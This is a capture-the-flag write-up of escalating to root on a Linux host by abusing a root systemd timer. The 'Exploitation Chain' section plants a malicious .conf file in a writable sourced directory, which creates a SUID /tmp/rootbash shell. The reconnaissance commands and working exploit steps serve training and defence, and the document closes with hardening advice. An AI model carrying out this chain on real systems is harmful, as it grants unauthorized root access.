# Case 03 — Linux Host, systemd Service Abuse and Privilege Escalation Without a Public Exploit

**Difficulty:** Hard  
**Environment:** Linux · systemd · File Permissions · Bash  
**Category:** Privilege Escalation · Linux Internals  
**Flag:** `FLAG{root_was_a_timer_not_a_kernel_bug}`

---

## Scenario

An internal Linux host accessible after an initial intrusion step. Starting point: a low-privilege user — no sudo, no reused passwords, no obvious kernel CVE. The challenge forced a real operating system analysis rather than running a ready-made exploit.

---

## Reconnaissance

Full system enumeration from a low-privilege shell:

```bash
# User context
id
groups
env

# Running processes and services
ps auxf
systemctl list-units --type=service
systemctl list-timers

# Capabilities
/sbin/getcap -r / 2>/dev/null

# Writable directories
find / -writable -type d 2>/dev/null | grep -v proc | grep -v sys

# SUID binaries
find / -perm -4000 2>/dev/null

# Cron jobs
crontab -l
ls -la /etc/cron*

# Custom binaries
ls -la /opt /srv /app /usr/local/bin
```

Nothing obvious. No SUID abuse, no writable `/etc/passwd`, no sudo misconfiguration.

The key finding came from `systemctl list-timers`:

```
NEXT        LEFT     LAST        PASSED   UNIT                    ACTIVATES
...         3min     ...         2min ago app-healthcheck.timer   app-healthcheck.service
```

A timer running every 5 minutes, triggering `app-healthcheck.service`.

### Inspecting the service

```bash
systemctl cat app-healthcheck.service
```

```ini
[Unit]
Description=Application Health Check

[Service]
Type=oneshot
User=root
ExecStart=/opt/app/scripts/healthcheck.sh
```

Runs as **root**. Now inspect the script:

```bash
cat /opt/app/scripts/healthcheck.sh
```

```bash
#!/bin/bash
source /opt/app/config/check_params.env
/opt/app/scripts/run_checks.sh
```

The script sources an external file. Check permissions:

```bash
ls -la /opt/app/config/
```

```
drwxrwxr-x  2 root appops  4096 May 10 12:00 .
-rw-r--r--  1 root appops   512 May 10 12:00 check_params.env
```

Directory is group-writable for `appops`. The current user is not in `appops`... but:

```bash
ls -la /opt/app/
```

```
drwxrwxr-x  5 root appops  4096 May 10 12:00 config
```

The parent directory is also group-writable. And:

```bash
find /opt/app -writable 2>/dev/null
```

Revealed a subdirectory under `config/` where the current user had write access due to inherited permissions from a previous deployment step.

---

## Exploitation Chain

### Step 1 — Understand the execution environment

The service runs as root via systemd. It sources `check_params.env` before executing. If that file can be modified, arbitrary environment variables — or even code — can be injected into the root context.

However, `check_params.env` itself was not directly writable. But a subdirectory included by the script was.

### Step 2 — Inject a payload via the writable path

The `run_checks.sh` script included configuration from a subdirectory:

```bash
for f in /opt/app/config/checks.d/*.conf; do source "$f"; done
```

The `checks.d/` directory was writable. Created a malicious `.conf` file:

```bash
cat > /opt/app/config/checks.d/pwn.conf << 'EOF'
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
```

### Step 3 — Wait for the timer

The systemd timer fires every 5 minutes. After the next execution:

```bash
ls -la /tmp/rootbash
# -rwsr-sr-x 1 root root ... /tmp/rootbash

/tmp/rootbash -p
# whoami → root
```

### Step 4 — Flag retrieval

```bash
cat /root/flag.txt
FLAG{root_was_a_timer_not_a_kernel_bug}
```

---

## Root Cause

| Finding | Risk |
|---|---|
| systemd service running as root calling user-influenced scripts | Privilege escalation via file injection |
| Group-writable directory in the execution path | Unauthorized modification of root-executed code |
| Inherited write permissions on subdirectory | Unexpected access due to directory permission propagation |
| No integrity check on sourced configuration files | Arbitrary code execution in root context |

---

## Lessons Learned

**For defenders:**
- Audit all systemd services running as root — especially those calling external scripts or sourcing configuration files
- Apply strict permissions to every file and directory in the execution path of privileged services — not just the script itself
- Use `ReadOnlyPaths=`, `ProtectSystem=`, and `NoNewPrivileges=` in systemd unit files to limit what a service can do even if called with root
- Regularly review the output of `systemctl list-timers` and `systemctl list-units` for non-standard services

**The key insight:** the vulnerability was not a CVE or a kernel bug. It was a logic flaw in how permissions were set across a directory tree. Understanding systemd execution context — user, environment, sourced files — was more valuable than any exploit database.
